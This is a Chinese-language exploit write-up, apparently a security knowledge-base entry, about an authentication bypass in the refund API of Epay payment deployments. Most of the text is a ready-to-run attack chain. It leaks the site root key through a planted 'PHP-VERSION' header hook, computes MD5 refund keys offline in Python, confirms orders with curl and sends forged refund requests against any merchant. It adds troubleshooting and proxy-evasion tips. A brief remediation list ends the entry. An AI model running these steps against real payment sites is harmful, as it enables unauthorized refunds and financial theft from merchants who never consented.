# Epay `/api.php?act=refundapi`：唯一鉴权因子是站点根密钥参与的 MD5

> 归类：auth-bypass（鉴权校验设计缺陷：签名以单密钥为唯一因子 + 业务门整体缺失）。
> 上游链条：`epay-vendor-composer-php-version-header-syskey-disclosure`（syskey 取得，kb 28451）→ `epay-api-php-act-order-syskey-derived-sign-cross-merchant-or`（同 syskey 读单，kb 28487）→ **本条：同 syskey 触发退款写路径**。
> 边界：本轮未持有 status>=1 的已支付单号，**未真实触发资金到账**；结论由「错 key → 密钥错误 / 正确 key → 业务层状态判断」的响应分层直接证明。

## 一句话结论

`act=refundapi` 分支的全部鉴权逻辑只有一行：

```php
if(!isset($_POST['key']) || $_POST['key']!==md5($trade_no.SYS_KEY.$trade_no))
    exit(json_encode(['code'=>-1,'msg'=>'密钥错误']));
```

签名原料是站点根密钥 `SYS_KEY`。而 SYS_KEY 可由部署持久化入口匿名取得（请求头 `PHP-VERSION: 70200` → `Set-Cookie: PHPSESSID=<32 位 syskey>`，见 kb 28451）。
⇒ **签名门等价于不存在**：掌握 syskey 的匿名者可离线为任意 `trade_no` 算出合法 key，零 Cookie 进入 `\lib\Order::refund()`。

## 与 `act=refund` 的业务门对照（源码级）

| 校验项 | `act=refund`（api.php:116-125） | `act=refundapi`（api.php:147-160） |
|---|---|---|
| `$conf['user_refund']` 全局开关 | 有 | **无** |
| 商户 `pid` + 商户 `key` 校验 | 有 | **无** |
| `$userrow['refund']==1` 商户退款开关 | 有 | **无** |
| 订单归属校验（`uid == $pid`） | 有 | **无** |

即：只要拿到任意已支付订单的 `trade_no`，无需任何账号、Cookie、后台会话、商户密钥，即可对**任意商户**发起退款。

## 前置条件

1. 目标为 maajiko/Epay 系部署，`includes/vendor/composer/{platform_check.php,autoload_real.php}` 含 PHP-VERSION 持久化入口。
2. 无需账号 / Cookie / 后台会话 / 商户密钥。
3. 一个 `status>=1` 的已支付 `trade_no`（可由同 syskey 的 `api.php?act=order` 单键读单取得，或收银台接口）。
4. `curl --noproxy '*'` 直连，串行 ≥3s（走代理会 TLS EOF / 改写响应）。

## 步骤 0：取得 SYS_KEY（零凭据）

```http
GET /cashier.php HTTP/2
Host: pay.<domain>
User-Agent: <浏览器 UA>
PHP-VERSION: 70200
```
```
HTTP/2 200
set-cookie: PHPSESSID=<32 位 SYS_KEY>
```
（头名必须是**连字符** `PHP-VERSION`；下划线形态会被 nginx `underscores_in_headers off` 在网关层丢弃。）

## 步骤 1：离线算两把签名（零发包，注意两侧因子不同）

```python
import hashlib
K = "<SYS_KEY>"            # 32 位站点根密钥
t = "<TRADE_NO>"
read_sign = hashlib.md5((K + t + K).encode()).hexdigest()   # act=order 读单
refund_key = hashlib.md5((t + K + t).encode()).hexdigest()  # act=refundapi 退款
```
⚠️ 两个公式的拼接顺序不一样，混用会一直吃「密钥错误」。

## 步骤 2：读单确认 status（status>=1 才是有效目标）

```bash
curl -sS -k --noproxy '*' -A "$UA" \
  "https://pay.<domain>/api.php?act=order&trade_no=<TRADE_NO>&sign=<read_sign>"
```
```json
{"code":1,"msg":"succ","trade_no":"<TRADE_NO>","type":"alipay","pid":1000,
 "addtime":"...","name":"...","money":"74.88","status":0}
```
细节见 kb 28487（该分支不校验 pid/key、不限 uid，单键查全库）。

## 步骤 3：基线——错 key 被拒

```http
POST /api.php?act=refundapi HTTP/1.1
Host: pay.<domain>
Content-Type: application/x-www-form-urlencoded

trade_no=<TRADE_NO>&money=0.01&key=deadbeef
```
```json
{"code":-1,"msg":"密钥错误"}
```
⇒ 门确实生效，不是「任意值放行」。

## 步骤 4（决定性）：syskey 算出的 key 通过签名门

```http
POST /api.php?act=refundapi HTTP/1.1
Host: pay.<domain>
Content-Type: application/x-www-form-urlencoded

trade_no=<TRADE_NO>&money=0.01&key=<refund_key>
```
```json
{"code":-1,"msg":"该订单状态不支持退款！"}
```

**判据：响应文案从「密钥错误」迁移为业务层状态判断** ⇒ 签名校验已通过，请求进入 `\lib\Order::refund()` 的前置状态检查；本例该单 `status=0`（未支付）才被拦下。若为已支付单（`status>=1`），该分支将直接执行退款并改写 `pre_order.status`。
两发之间**只改了 `key`**，属单变量差分，结论无歧义。

## 步骤 5：证否腿（key 与 trade_no 强绑定）

```
trade_no=2020010100000099999（不存在单号）+ md5(tn.SYS_KEY.tn)
→ {"code":-1,"msg":"密钥错误"}
```
⇒ 签名绑单号，不能跨单复用；必须先取得目标单号（步骤 2 或收银台接口）。**不要把这一条误读成"接口不可用"**——它只否掉了"一把 key 打全站"的假设。

## 判据表

| 观测 | 结论 |
|---|---|
| 错 key → `{"code":-1,"msg":"密钥错误"}` | 签名门生效（基线） |
| syskey 算出的 key + 存在单号 → `{"code":-1,"msg":"该订单状态不支持退款！"}` | **签名门已过**，进入业务层状态判断 |
| syskey 算出的 key + 不存在单号 → 「密钥错误」 | key 与 trade_no 强绑定（不是任意 key 放行） |
| 读单回 `status>=1` 且驳回文案非状态类 | 该单可被直接退款（资金动作） |

## 失败时的常见原因

1. **拼错公式**：退款是 `md5(trade_no + SYS_KEY + trade_no)`，读单是 `md5(SYS_KEY + trade_no + SYS_KEY)`。
2. **SYS_KEY 取错/为空**：`PHP-VERSION` 头名用下划线会被网关丢弃；换不同匿名入口（cashier.php / submit.php 等任何 require includes/common.php 的页面）重取。
3. **单号不存在**：先用 `act=order` 读一次确认；epay 文档里的示例号是假号。
4. **走了代理**：000 / TLS EOF / 响应被改写 → 必须 `--noproxy '*'`。
5. **一直「密钥错误」但公式自检无误**：确认 `trade_no` 字符串原样拼接（不去前导零、不加引号、不做 URL 编码后再算）。
6. 若目标没有持久化入口（新版已清理 vendor），这条链断在步骤 0，不要继续硬猜 syskey。

## 危害边界（如实）

- **已实证**：签名门可被 syskey 完全绕过（文案分层为硬证据）；同一 key 派生规则可跨商户，不需任何账号。
- **未实证**：未持有 `status>=1` 的已支付单号，故**未真实触发退款到账**；不主张实际资金损失已发生。
- 持久化入口只回吐 syskey，不含代码执行/写文件原语 ⇒ 本条不主张服务器权限，按「凭据泄露 → 资金接口访问控制验证」利用。
- 复现请只用自有测试单，跨商户退款需明确授权。

## 修复要点（给防守方）

1. 移除 `includes/vendor/composer/*` 的持久化注入并轮换 SYS_KEY（轮换后所有签名派生值失效）。
2. `refundapi` 补齐 `user_refund` 开关、商户 `pid`/`key`、`userrow['refund']==1` 与订单归属校验。
3. 签名不得以单密钥为唯一因子：引入商户级密钥参与。
4. nginx/WAF 层直接丢弃任何名字含 `PHP-VERSION` / `PHP_VERSION` 的请求头。